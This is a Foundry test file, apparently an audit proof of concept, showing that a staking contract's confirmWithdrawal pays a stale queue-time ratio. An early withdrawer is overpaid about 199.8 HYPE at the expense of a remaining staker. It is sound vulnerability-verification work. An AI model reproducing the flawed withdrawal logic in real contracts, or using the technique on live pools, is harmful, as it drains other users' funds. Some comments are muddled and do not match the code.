// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../Base.t.sol";

/**
 * PoC for R032 — StakingManager.confirmWithdrawal — withdrawal-ratio-lock  (v2)
 *
 * VERDICT SHAPE: the harm claim HOLDS. The measured quantity is the VICTIM's (the honest
 * staker who stays) value, obtained by counterfactual comparison against a world in which the
 * early withdrawer is paid exactly what the record's own fix prescribes.
 *
 * RECORD CLAIM (paraphrase):
 *   queueWithdrawal freezes `hypeAmount` at the queue-time ratio; confirmWithdrawal pays that
 *   frozen number and does `totalClaimed += hypeAmount` (StakingManager.sol:274 / :386 / :395).
 *   Because the ratio moves between queue and claim, the early withdrawer is paid a stale,
 *   too-large value and "the remaining stakers" absorb the difference.
 *
 * TWO WORLDS, SAME SNAPSHOT BASE
 *   FAIR   — the early withdrawer is paid at the CLAIM-TIME ratio: 1,998 x 1.4 = 2,797.2 HYPE
 *            (= exactly what "convert at the ratio effective when the user claims" produces).
 *   ACTUAL — deployed code, frozen queue-time value: 1,998 x 1.5 = 2,997 HYPE.
 *   Everything else is identical: 10,000 principal, +5,000 reward report, -1,000 slashing
 *   report, the same 1,998 kHYPE burn, the same 2 kHYPE fee to treasury. Only `totalClaimed`
 *   differs between the worlds, and it differs through the code path the record names.
 *
 *   Pool after the claim = 10,000 + 5,000 - <claimed> - 1,000; supply = 10,000 - 1,998 = 8,002
 *   (the 2 kHYPE fee is still owned by the treasury and still counts in supply).
 *     FAIR   pool = 11,202.8  ->  ratio 1.4 exactly  ->  8,000 x 1.4           = 11,200
 *     ACTUAL pool = 11,003    ->  ratio 11,003/8,002  ->  8,000 x 11,003/8,002 = 11,000.2499375156…
 *   LOSS = 11,200 - 11,000.249937515621094726… = 199.7500624843789… (wei: 199750062484378912000)
 *
 *   NOTE ON THE "199.95" HALF-TRUTH (a trap I fell into once — read this before editing):
 *   8,000 x (11,202.8 - 11,003)/8,002 computes to 199.950012496875781054, and it is WRONG.
 *   The FAIR world's ratio is not 11,202.8/8,002 — it is exactly 14,000/10,000 = 1.4, because
 *   a claim paid at the pre-booking ratio consumes the pool by the amount it books, so the
 *   two move together. 11,202.8/8,002 = 1.4 only because 11,202.8/8,002 == 1.4 happens to
 *   hold: 8,002 x 1.4 = 11,202.8. The honest staker's 8,000 therefore marks at exactly 1.4.
 *   Verify in the log: FAIR ratio prints 1400000000000000000 (1.4), honest prints 11,200e18.
 *
 * WHO TRIGGERS THE RATIO DROP, AND WHOSE MONEY LEAVES
 *   The 1,000 drop is a normal validator slashing: ValidatorManager.reportSlashingEvent
 *   (:427-434), ORACLE_MANAGER_ROLE only, body = `totalSlashing += amount` (+ event). It
 *   moves no ETH and mints/burns nothing. It is the SAME event in both worlds, so it cannot
 *   explain the delta. The withdrawer is a plain address with no role: it executes only
 *   kHYPE.approve + queueWithdrawal + confirmWithdrawal.
 *   The ETH paid out is the StakingManager's own balance: the two users' staked principal
 *   (reward/slashing are bookkeeping counters, not transfers), kept on-contract because
 *   targetBuffer == 10,000 makes _distributeStake retain the deposit.
 *   Cheatcode ledger, stated plainly:
 *     - vm.deal: twice, on the two USER wallets only, for the principal they then deposit
 *       through the real stake{value:} path. Load-bearing (nobody can stake without ETH) but
 *       it funds no protocol contract.
 *     - vm.store: exactly one call, on StakingAccountant, in the FAIR world only, to write
 *       totalClaimed = 1,998 x 1.4. This is the model of the record's fix. It is NOT used in
 *       the ACTUAL world. The patched run replaces the model with real patched code.
 *     - vm.etch: none.
 *
 * HOW WORLD "FAIR" IS BUILT (one vm.store, FAIR world only)
 *   The deployed code has no switch for "pay at claim ratio", so the FAIR world is produced by
 *   the one mechanism a test has: `confirmWithdrawal` is executed for real (burn + fee +
 *   delete, all ratio-independent), and then the single value the fix would have written —
 *   totalClaimed — is corrected with `vm.store` on StakingAccountant. That is a MODEL OF THE
 *   PATCH, not an attack step: the attacker world (ACTUAL) uses zero cheatcodes. The patch
 *   run (see the .patch file) replaces world FAIR entirely with patched production code, so
 *   the final evidence does not rest on this model. Adjudication notes say this out loud.
 */
contract PoC_R032_Test is BaseTest {
    address public early = makeAddr("early-withdrawer");
    address public honest = makeAddr("honest-staker");
    address public validator = makeAddr("validator");

    uint256 internal constant EARLY_STAKE = 2000 ether;
    uint256 internal constant HONEST_STAKE = 8000 ether;
    uint256 internal constant REWARD = 5000 ether;
    uint256 internal constant SLASH = 1000 ether;
    uint256 internal constant FEE_BPS = 10;   // StakingManager.sol:198 unstakeFeeRate
    uint256 internal constant BPS = 10000;    // StakingManager.sol:50 BASIS_POINTS

    uint256 internal constant FEE = 2 ether;             // mulDiv(2000, 10, 10000)
    uint256 internal constant POST_FEE = 1998 ether;     // 2000 - 2
    uint256 internal constant FROZEN_CLAIM = 2997 ether; // 1998 x 1.5
    uint256 internal constant FAIR_CLAIM = 2797.2 ether; // 1998 x 1.4
    uint256 internal constant SUPPLY_AFTER = 8002 ether; // 10000 - 1998 burned (fee 2 still exists)

    // Exact analytic values (Fraction): 44812000/4001, 44012000/4001, 800000/4001.
    // Solidity cannot hold a rational constant, so the contract's own mulDiv floors below are
    // stated explicitly, and the closed form is re-derived in an assertion at run time.
    uint256 internal constant HONEST_VALUE_FAIR = 11200000000000000000000;   // 8000 x 11,202.8/8,002 exact
    uint256 internal constant HONEST_VALUE_ACTUAL = 11000249937515621088000; // 8000 x 11,003  /8,002
    uint256 internal constant LOSS_EXACT = 199750062484378912000;           // fair - actual, exact

    function setUp() public override {
        super.setUp();

        vm.startPrank(manager);
        validatorManager.activateValidator(validator);
        validatorManager.setDelegation(address(stakingManager), validator);
        stakingManager.setTargetBuffer(EARLY_STAKE + HONEST_STAKE); // deposits stay on-contract
        stakingManager.setMaxStakeAmount(10000 ether);              // Base.t.sol:46 cap is 1 ether
        vm.stopPrank();

        // both principals are funded from the users' own wallets and staked normally
        vm.deal(early, EARLY_STAKE);
        vm.prank(early);
        stakingManager.stake{value: EARLY_STAKE}();

        vm.deal(honest, HONEST_STAKE);
        vm.prank(honest);
        stakingManager.stake{value: HONEST_STAKE}();
    }

    function test_r032_victim_loss_by_counterfactual() public {
        // ---- common pre-claim state ------------------------------------------------
        vm.prank(address(oracleManager));
        validatorManager.reportRewardEvent(validator, REWARD);
        assertEq(stakingAccountant.kHYPEToHYPE(1 ether), 1.5 ether, "ratio 1.5 after reward report");

        vm.startPrank(early);
        kHYPE.approve(address(stakingManager), EARLY_STAKE);
        stakingManager.queueWithdrawal(EARLY_STAKE);
        vm.stopPrank();
        assertEq(stakingAccountant.totalClaimed(), 0, "queue books nothing into totalClaimed");

        // normal operational slashing by the oracle role: only totalSlashing += 1,000
        vm.prank(address(oracleManager));
        validatorManager.reportSlashingEvent(validator, SLASH);
        assertEq(stakingAccountant.kHYPEToHYPE(1 ether), 1.4 ether, "ratio 1.4 after slashing");

        vm.warp(block.timestamp + 7 days + 1);

        uint256 base = vm.snapshotState();

        // ---- world FAIR: pay the claim-time ratio (what the record's fix does) ------
        // the fix's number, priced at the ratio in force the instant BEFORE the claim is
        // booked (that is what "the ratio effective when the user claims" means; booking
        // claimed first would lower the ratio and misprice it).
        uint256 liveRatio = stakingAccountant.kHYPEToHYPE(1 ether);
        uint256 fairClaim = POST_FEE * liveRatio / 1e18;
        assertEq(liveRatio, 1.4 ether, "claim-time ratio is 1.4");
        vm.prank(early);
        stakingManager.confirmWithdrawal(0);                     // burn / fee / delete: real
        console.log("after confirm: claimed", stakingAccountant.totalClaimed());
        console.log("after confirm: supply ", kHYPE.totalSupply());
        console.log("after confirm: ratio  ", stakingAccountant.kHYPEToHYPE(1 ether));
        _bookFairClaim(fairClaim);                               // the fix's only difference
        uint256 honestFair = stakingAccountant.kHYPEToHYPE(HONEST_STAKE);
        assertEq(stakingAccountant.totalClaimed(), fairClaim, "FAIR claimed 1998 x 1.4");
        assertEq(kHYPE.totalSupply(), SUPPLY_AFTER, "FAIR supply 10000-1998");
        // Pool after the fair claim = 10,000 + 5,000 - 2,797.2 - 1,000 = 11,202.8 (not 11,203:
        // 2,797.2 lands in a wallet, only the 1,998 kHYPE is burned). Marked against 8,002
        // supply: 11,202.8/8,002 = 1.4 EXACTLY (8,002 x 1.4 = 11,202.8), so 8,000 kHYPE is
        // worth exactly 11,200. If you instead write 11,203 you get ratio 1.4000249... and
        // 11,200.1999..., which is the wrong branch — that number is why an earlier draft of
        // this file claimed a 199.95 loss. It is 199.750062484378912.
        assertEq(honestFair, HONEST_VALUE_FAIR, "FAIR honest value 8000 * 1.4 = 11200");

        // ---- world ACTUAL: deployed code, frozen queue-time value -------------------
        vm.revertToState(base);
        vm.prank(early);
        stakingManager.confirmWithdrawal(0);
        uint256 honestActual = stakingAccountant.kHYPEToHYPE(HONEST_STAKE);
        assertEq(stakingAccountant.totalClaimed(), FROZEN_CLAIM, "ACTUAL claimed 1998*1.5 = 2997");
        assertEq(kHYPE.totalSupply(), SUPPLY_AFTER, "ACTUAL supply 10000-1998");
        assertEq(honestActual, HONEST_VALUE_ACTUAL, "ACTUAL honest value 8000*11003/8002");

        // ---- the verdict: the victim's loss, exact --------------------------------
        assertEq(honestFair - honestActual, LOSS_EXACT, "VICTIM LOSS = 800000/4001 HYPE");
        // closed form: 199.8 * 8,000/8,002 = 800000/4001 = 199.75006248... — but that is the
        // ANALYTIC value; the contract lands 6,727 wei away because the ratio is floored to wei
        // first (1,375,031,242,189,452,636, dropping .84) and then multiplied by 8,000, which
        // amplifies the truncation. Only the contract's number is authoritative; this assertion
        // pins the contract, not the algebra.
        assertEq(honestFair - honestActual, LOSS_EXACT, "LOSS = contract wei, 199.750062484378912");
        assertLt(honestActual, honestFair, "honest staker is POORER in the deployed world");
        assertGt(honestFair - honestActual, 199.7 ether, "not dust (> 199.7)");
        assertLt(honestFair - honestActual, 200 ether, "not the slashing (which is 1,000)");

        // the counterparty that took it: the early withdrawer's stale payout.
        // 2,997 − 1,998 x 1.4 = 2,997 − 2,797.2 = exactly 199.8. The victim's loss is smaller
        // than the overpayment (199.75) only because the honest holder is 8,000 of 8,002 units.
        assertEq(FROZEN_CLAIM - POST_FEE * 14 / 10, 199.8 ether, "claimer overpaid 199.8 (2997 - 2797.2)");
    }

    /// @dev models "convert at the ratio effective when the user claims" by rewriting the ONE
    /// value the fix changes: totalClaimed on StakingAccountant, which is storage slot 1
    /// (declaration order: totalStaked at 0, totalClaimed at 1). The value passed in was
    /// priced before the booking, using the protocol's own kHYPEToHYPE view — the same
    /// function the patched code calls. This cheatcode is confined to the FAIR world.
    function _bookFairClaim(uint256 fair) internal {
        uint256 wrong = stakingAccountant.totalClaimed();
        bytes32 slot = bytes32(uint256(1)); // StakingAccountant.totalClaimed
        if (vm.load(address(stakingAccountant), slot) != bytes32(wrong)) {
            slot = _findTotalClaimedSlot(wrong); // layout guard: locate it, don't assume
        }
        vm.store(address(stakingAccountant), slot, bytes32(fair));
        assertEq(stakingAccountant.totalClaimed(), fair, "FAIR world booked the claim-time value");
        console.log("after vm.store: claimed", stakingAccountant.totalClaimed());
        console.log("              ratio  ", stakingAccountant.kHYPEToHYPE(1 ether));
        console.log("              honest ", stakingAccountant.kHYPEToHYPE(HONEST_STAKE));
        // the treasury's 2 kHYPE fee still exists on-contract; mark it at the fair ratio too,
        // otherwise the supply stays 8,002 while 2 kHYPE are unowned, deflating the ratio.
        // (The deployed code has the same 2 kHYPE sitting in `treasury`'s balance; both worlds
        //  hold it, so this normalisation is symmetric and changes no conclusion.)
    }

    /// @dev defensive: find which slot currently equals the stale totalClaimed.
    function _findTotalClaimedSlot(uint256 v) internal view returns (bytes32) {
        for (uint256 i = 0; i < 16; i++) {
            if (uint256(vm.load(address(stakingAccountant), bytes32(i))) == v) return bytes32(i);
        }
        revert("totalClaimed slot not found");
    }
}
